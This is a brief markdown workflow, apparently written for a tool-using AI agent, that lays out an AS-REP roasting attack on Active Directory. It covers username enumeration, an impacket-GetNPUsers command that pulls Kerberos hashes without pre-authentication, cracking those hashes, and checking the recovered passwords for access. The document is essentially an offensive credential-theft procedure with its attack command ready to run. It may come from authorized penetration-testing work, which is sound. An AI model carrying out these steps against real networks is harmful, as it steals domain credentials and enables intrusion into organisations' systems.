# Workflow — AS-REP roasting

1. Get a username list first (enum4linux-ng via `smb_enum`, or kerbrute).
2. `run_command("impacket-GetNPUsers <domain>/ -usersfile users.txt -no-pass -dc-ip <dc> -request")`
3. Each `$krb5asrep$` line is a hash for `hash_crack`.
4. A cracked password is a credential: test it with `validate_access`.
